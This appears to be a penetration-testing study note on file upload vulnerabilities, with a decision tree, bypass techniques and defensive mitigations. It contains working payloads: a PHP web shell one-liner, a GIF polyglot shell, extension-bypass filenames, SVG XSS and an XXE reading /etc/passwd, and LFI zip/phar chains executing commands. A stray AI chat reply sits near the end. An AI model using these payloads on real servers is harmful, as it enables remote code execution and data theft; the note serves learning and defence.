# 08 — File Upload Vulnerabilities
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WEB_HUB]]

> [!TLDR]
> **WHEN:** An application allows users to upload files (e.g., profile pictures, documents) with insufficient server-side validation.
>
> **FLOW:** IDENTIFY VALIDATION TYPE → BYPASS CLIENT/SERVER FILTERS → UPLOAD MALICIOUS PAYLOAD → EXECUTE (RCE/XSS/XXE)
>
> **PRIMARY CHECKS:** Burp Suite Intercept, DevTools, Double Extensions (`shell.jpg.php`), Reverse Double (`shell.php.jpg`), `exiftool`, SVG payloads
>
> **GOAL:** Achieve Remote Code Execution (RCE), Cross-Site Scripting (XSS), or XXE by uploading and executing a malicious file, or chain with LFI for full compromise.

---

## 🎯 OBJECTIVE

Exploit weak file upload mechanisms to upload and execute arbitrary code. This involves bypassing front-end JavaScript checks, circumventing server-side blacklists/whitelists via extension manipulation or character injection, or abusing "secure" limited file types (like SVG or images) to trigger secondary vulnerabilities.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Fuzz file extensions using Burp Intruder or ffuf
# Payload position: filename="shell.§ext§"
# Wordlist: SecLists/Discovery/Web-Content/Common-PHP-Filenames.txt or custom PHP extensions
```

## Manual

### Client-Side Validation Indicators
- File dialog is restricted (e.g., "Only images allowed").
- Error message appears *instantly* without a network request.
- Upload button is disabled via JavaScript upon selecting a disallowed file.

### Server-Side Validation Indicators
- Network request is sent, but the server responds with:
  - `403 Forbidden`
  - `406 Not Acceptable`
  - Custom error: "Extension not allowed" or "Only images are allowed".

> [!CHECK]  
> **Look for:**
> - The exact error message to determine if it's a blacklist ("X not allowed") or whitelist ("Only Y allowed").
> - HTTP response codes and length differences when testing different extensions.

---

# 🧭 02 — DECISION TREE

```text
                     FILE UPLOAD FORM IDENTIFIED
                          │
                          ▼
                 Is validation Client-Side only?
                 (No network request on block)
                    │           │
                   YES          NO (Server-Side)
                    │           │
                    ▼           ▼
              DevTools/Burp  Is it a Blacklist or Whitelist?
              Bypass              │
                    │      ┌──────┴──────┐
                    ▼      ▼             ▼
              Upload Shell  Blacklist    Strict Whitelist
                                │             │
                                ▼             ▼
                          Fuzz Extensions  Double Extension
                          (.phtml, .php5)  (shell.jpg.php)
                                │             │
                                ▼             ▼
                          Still Blocked?   Reverse Double
                                │          (shell.php.jpg)
                                ▼             │
                          Character Injection │
                          (%00, %20, :) ◄─────┘
                                │
                                ▼
                          Is upload strictly limited 
                          to safe types (e.g., images)?
                                │
                               YES
                                │
                                ▼
                          Abuse File Type:
                          - SVG XSS / XXE
                          - Image Metadata XSS (exiftool)
                          - Combine with LFI (Zip/Phar)
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Client-Side Validation Bypass

> [!WHEN]  
> The application relies solely on JavaScript to check file extensions before submission.

### EXPLOIT (Method A: Browser DevTools)
1. Press `F12` or `Ctrl+Shift+C` to open Inspector.
2. Locate the `<input type="file">` element.
3. Delete the `onchange="checkFile(this)"` and `accept=".jpg,.png"` attributes.
4. Select your `.php` shell and click Upload.

### EXPLOIT (Method B: Burp Suite Intercept)
1. Configure browser to proxy through Burp.
2. Select a valid `.jpg` file and click Upload.
3. Intercept the request in Burp.
4. Change `filename="valid.jpg"` to `filename="shell.php"`.
5. Replace the image binary content with `<?php system($_REQUEST['cmd']); ?>`.
6. Forward the request.

---

## Attack Vector 2 — Server-Side Blacklist/Whitelist Bypass

> [!WHEN]  
> The server validates the extension but uses a weak regex or incomplete list.

### EXPLOIT (Blacklist Fuzzing)
If `.php` is blocked, test alternative PHP extensions:
```text
.phtml, .php3, .php4, .php5, .php7, .phar, .inc, .pht
```

### EXPLOIT (Double Extension)
If the whitelist regex checks if the filename *contains* `.jpg` (e.g., `/.*\.jpg/`):
```text
filename="shell.jpg.php"
```
*Result: Passes the `.jpg` check, but Apache executes it as PHP because it ends in `.php`.*

### EXPLOIT (Reverse Double Extension)
If the whitelist regex is strict and checks the *end* of the string (e.g., `/.*\.jpg$/`), but the web server is misconfigured to execute files *containing* `.php`:
```text
filename="shell.php.jpg"
```
*Result: Passes the strict `.jpg` ending check. Apache's `FilesMatch ".+\.ph(ar|p|tml)"` directive executes it as PHP.*

### EXPLOIT (Character Injection)
Inject special characters to truncate or confuse the parser:
```text
# Null Byte Injection (PHP < 5.3.4)
filename="shell.php%00.jpg"

# Space Injection
filename="shell.php%20.jpg"

# Windows Colon Injection (IIS/Windows)
filename="shell.aspx:.jpg"
```

---

## Attack Vector 3 — Limited File Type Exploitation

> [!WHEN]  
> The server strictly enforces image/document uploads and validates magic bytes, blocking all script extensions.

### EXPLOIT (SVG XSS / XXE)
SVG files are XML-based and can contain executable JavaScript or XXE payloads.
```xml
<!-- SVG XSS -->
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"></svg>

<!-- SVG XXE (Read /etc/passwd) -->
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<svg>&xxe;</svg>
```

### EXPLOIT (Image Metadata Injection)
Inject XSS payloads into image metadata using `exiftool`.
```bash
# Inject payload into the Comment field
exiftool -Comment='"><img src=1 onerror=alert(document.domain)>' valid_image.jpg

# Upload the modified image. If the app renders the EXIF data unsafely, XSS triggers.
```

---

## Attack Vector 4 — File Upload + LFI Combination

> [!WHEN]  
> You can upload a file, but it's saved with a randomized name or in a directory where execution is disabled. However, an LFI vulnerability exists elsewhere.

### EXPLOIT (Malicious Image)
1. Create a polyglot file: `echo 'GIF89a<?php system($_GET["cmd"]); ?>' > shell.gif`
2. Upload `shell.gif`.
3. Use LFI to include and execute it:
   ```text
   http://target.com/lfi.php?file=../../../../var/www/uploads/shell.gif&cmd=id
   ```

### EXPLOIT (Zip/Phar Wrappers)
1. Create `shell.php` and zip it: `zip shell.zip shell.php`
2. Rename to bypass filters: `mv shell.zip shell.jpg`
3. Upload `shell.jpg`.
4. Exploit LFI using the `zip://` or `phar://` wrapper:
   ```text
   http://target.com/lfi.php?file=zip://../../../../var/www/uploads/shell.jpg%23shell.php&cmd=id
   ```

---

# 🧪 04 — VERIFICATION

After uploading:

```bash
# 1. Locate the uploaded file (check response, source code, or common paths like /uploads/)
curl -I http://target.com/uploads/shell.php

# 2. Test RCE
curl "http://target.com/uploads/shell.php?cmd=whoami"

# 3. Test XSS (if limited upload)
# Open the uploaded image/SVG URL in a browser and check for the alert
```

> [!SUCCESS]  
> The server executes the embedded code, returns the command output, or triggers the XSS/XXE payload.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Leaving web shells or malicious SVGs on a server is a persistent security risk and a major forensic artifact.

### Action
```bash
# Delete the uploaded file if you have the path and permissions
curl -X DELETE http://target.com/uploads/shell.php 
# OR use the web app's "delete profile picture" functionality

# If you modified EXIF data on a legitimate file, restore the original if possible
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
FILE UPLOAD EXPLOITATION
│
├── Client-Side Block? → DevTools (remove onchange) OR Burp Intercept
│
├── Server-Side Blacklist? → Fuzz extensions (.phtml, .php5, .inc)
│
├── Server-Side Whitelist? 
│      ├── Double Extension: shell.jpg.php
│      ├── Reverse Double: shell.php.jpg
│      └── Character Injection: shell.php%00.jpg, shell.aspx:.jpg
│
├── Strict Content Validation? 
│      ├── SVG XSS / XXE
│      ├── Image Metadata XSS (exiftool)
│      └── Upload + LFI Chain (Zip/Phar wrappers)
│
└── Verify Execution → Cleanup
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Payload / Technique |
|---|---|
| Client-Side Bypass | Remove `onchange`/`accept` in DevTools, or modify request in Burp |
| Blacklist Bypass | `.phtml`, `.php3`, `.php5`, `.phar`, `.inc` |
| Double Extension | `shell.jpg.php` |
| Reverse Double Ext | `shell.php.jpg` (exploits Apache `FilesMatch` without `$`) |
| Null Byte (PHP < 5.3) | `shell.php%00.jpg` |
| Windows Colon | `shell.aspx:.jpg` |
| SVG XSS | `<svg onload="alert(1)">` |
| SVG XXE | `<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]><svg>&xxe;</svg>` |
| Image Metadata XSS | `exiftool -Comment='"><img src=x onerror=alert(1)>' img.jpg` |
| LFI + Upload (Zip) | `?file=zip://path/to/shell.jpg%23shell.php&cmd=id` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| Client-Side Bypass | N/A (Expected behavior) | **Never** rely on client-side validation for security. |
| Extension Bypass | WAF rules blocking `.php`, `.phtml`, etc. | **Dual Validation:** Strict Whitelist (regex ending with `$`) + Blacklist. |
| Content Spoofing | Mismatch between `Content-Type` header and file magic bytes | **Magic Byte Validation:** Use `finfo_file()` to verify actual file content matches the extension. |
| Execution in Upload Dir | Web shell access logs | **Disable Execution:** Apache: `php_flag engine off` in `.htaccess`. Nginx: `location ~ \.php$ { deny all; }` in upload dir. |
| Direct Access / LFI | Requests to `/uploads/` | **Isolate Storage:** Store files outside webroot, serve via controlled PHP script with randomized UUID filenames. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Extension validation is not enough.** An attacker can easily manipulate filenames. True security requires defense-in-depth: a strict server-side whitelist, magic byte (content) verification, disabling script execution in the upload directory, and serving files via a controlled, randomized naming scheme. If direct execution is blocked, always check for secondary impacts like XSS, XXE, or LFI chaining.

> [!TLDR]  
> **1. Identify Validation Type → 2. Bypass (DevTools/Burp/Double Ext/Char Injection) → 3. If blocked, abuse file type (SVG/Exif) → 4. Chain with LFI if needed → 5. Execute & Cleanup.**

---

This completes the **08_File_Upload.md** entry for your `03_WEB` directory! 

Would you like to proceed with formatting another web vulnerability (e.g., **09_Command_Injection**, **10_SQL_Injection**, **11_SSTI**), or move to a different section of your manual?

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WEB_HUB]]  ·  Manual home → [[README]]

> [!NOTE] 🔗 Related
> [[🕸️ 03_Web_Shells]]
